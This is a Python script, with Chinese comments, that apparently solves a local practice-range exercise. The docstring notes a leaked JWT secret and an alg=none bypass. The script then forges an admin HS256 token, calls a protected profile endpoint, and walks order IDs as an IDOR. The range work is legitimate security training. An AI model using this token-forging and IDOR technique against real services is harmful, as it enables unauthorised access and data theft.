#!/usr/bin/env python3
"""js-reverse-sign 等价签名实现 + 受保护接口验证。

结论:
  目标 http://127.0.0.1:8899 是 ARTEX 通用靶场。前端无 JS("签名"并非 HMAC 请求参数),
  其唯一"请求签名/校验凭证"即 JWT。服务端签名算法:
    header  = {"alg":"HS256","typ":"JWT"}          # base64url(JSON, 紧凑, 无填充)
    payload = {"sub","role","tenant"}
    signing_input = header_b64 + "." + payload_b64
    sig     = HMAC-SHA256(JWT_SECRET, signing_input)
  JWT_SECRET = b"range-demo-secret-do-not-reuse"  (源码泄露)
  且 verify_jwt 实现宽松: alg=none 直接放行且不验签 —— 等价"签名短路"点。

本脚本用自实现 HS256 本地复算签名, 不使用 /api/login, 直接调用受保护接口验证。
"""
import base64, hashlib, hmac, json, urllib.request, urllib.error

BASE = "http://127.0.0.1:8899"
SECRET = b"range-demo-secret-do-not-reuse"  # 由 range_server.py 源码还原


def b64u(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def sign_jwt(payload: dict) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    h = b64u(json.dumps(header, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    inp = f"{h}.{p}".encode()
    sig = b64u(hmac.new(SECRET, inp, hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"


def req(path, token=None, headers=None, method="GET", body=None):
    h = dict(headers or {})
    if token:
        h["Authorization"] = "Bearer " + token
    data = json.dumps(body).encode() if body is not None else None
    if data:
        h["Content-Type"] = "application/json"
    r = urllib.request.Request(BASE + path, headers=h, data=data, method=method)
    try:
        with urllib.request.urlopen(r, timeout=8) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


print("=== A. 自算 HS256 签名(不 login) ===")
tok = sign_jwt({"sub": "root", "role": "admin", "tenant": "t0"})
print("token:", tok)

print("\n=== B. 用自算签名调用受保护接口 /api/user/profile ===")
s, b = req("/api/user/profile", token=tok)
print(s, b)

print("\n=== C. 自算签名越权 IDOR /api/orders/1,2,3 ===")
for oid in (1, 2, 3):
    s, b = req(f"/api/orders/{oid}", token=tok)
    print(f"order {oid}:", s, b.replace("\n", " ")[:200])

print("\n=== D. HS256 签名被服务端接受(受保护接口 200) 即为验收达成 ===")
